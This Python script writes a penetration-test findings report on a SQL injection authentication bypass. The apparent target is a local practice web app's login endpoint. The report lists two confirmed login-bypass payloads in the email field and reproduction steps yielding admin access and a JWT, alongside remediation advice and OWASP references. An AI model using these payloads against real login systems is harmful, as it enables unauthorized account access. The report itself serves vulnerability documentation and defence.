import json
import datetime
from pathlib import Path

# SQL Injection Findings Report
findings = {
    "title": "SQL Injection - Authentication Bypass",
    "severity": "CRITICAL",
    "cwe": "CWE-89, CWE-287",
    "owasp": "A03:2021 - Injection",
    "target_url": "http://127.0.0.1:3000/rest/user/login",
    "method": "POST",
    "content_type": "application/json",
    "vulnerable_fields": ["email"],
    
    "description": "The login endpoint is vulnerable to SQL injection in the email parameter, allowing attackers to bypass authentication without valid credentials.",
    
    "confirmed_payloads": [
        {
            "payload": {"email": "'' OR '1'='1' --'", "password": ""},
            "status": 200,
            "result": "Authentication bypass successful - received JWT token"
        },
        {
            "payload": {"email": "'' OR 1=1--'", "password": ""},
            "status": 200,
            "result": "Authentication bypass successful - received JWT token"
        }
    ],
    
    "impact": {
        "confidentiality": "High - Unauthorized admin access achieved",
        "integrity": "High - Ability to modify any user data",
        "availability": "Medium - Potential for account takeover",
        "jwt_token_obtained": True,
        "admin_access_gained": True
    },
    
    "steps_to_reproduce": [
        "1. Send POST request to /rest/user/login with Content-Type: application/json",
        "2. Use email payload: '' OR '1'='1' --'",
        "3. Leave password field empty or use any value",
        "4. Verify 200 status code and JWT token in response"
    ],
    
    "remediation": [
        "1. Use parameterized queries/prepared statements",
        "2. Implement strict email validation with regex",
        "3. Deploy WAF rules for SQL injection patterns",
        "4. Use ORM instead of raw SQL queries",
        "5. Apply least privilege principle to DB accounts"
    ],
    
    "references": [
        "https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html",
        "https://cwe.mitre.org/data/definitions/89.html"
    ],
    
    "tested_on": datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
    "report_version": "1.0"
}

# Write to file
output_path = Path("/tmp/sqli_critical_findings.json")
with open(output_path, 'w') as f:
    json.dump(findings, f, indent=2)

print(f"Findings report saved to: {output_path}")
print(f"\nKey Finding: CRITICAL - SQL Injection Authentication Bypass")
print(f"Vulnerability confirmed with working payloads that grant admin access")
print(f"\nSummary:")
print(f"  - Severity: {findings['severity']}")
print(f"  - Target: {findings['target_url']}")
print(f"  - Confirmed Payloads: {len(findings['confirmed_payloads'])}")
print(f"  - Admin Access Achieved: Yes")
